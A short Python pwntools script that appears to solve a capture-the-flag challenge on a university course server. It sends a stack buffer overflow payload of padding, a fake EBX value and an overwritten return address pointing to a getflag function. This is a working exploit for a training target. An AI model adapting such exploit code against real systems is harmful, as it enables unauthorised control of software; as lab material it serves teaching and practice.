from pwn import *

SERVER = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25155

# Connect to the remote server
conn = remote(SERVER, PORT)

# EIP
getflag_address = 0x080487d9 

# see markdown for a better explanation
fake_ebx = 0x0804a001

payload = b"A" * 36 # padding
payload += p32(fake_ebx) # overwrite EBX
payload += b"A" * 4 # padding
payload += p32(getflag_address) # overwrite EIP

log.info(
    f"payload: {payload}"
)

conn.sendline(payload)

print(conn.recvall())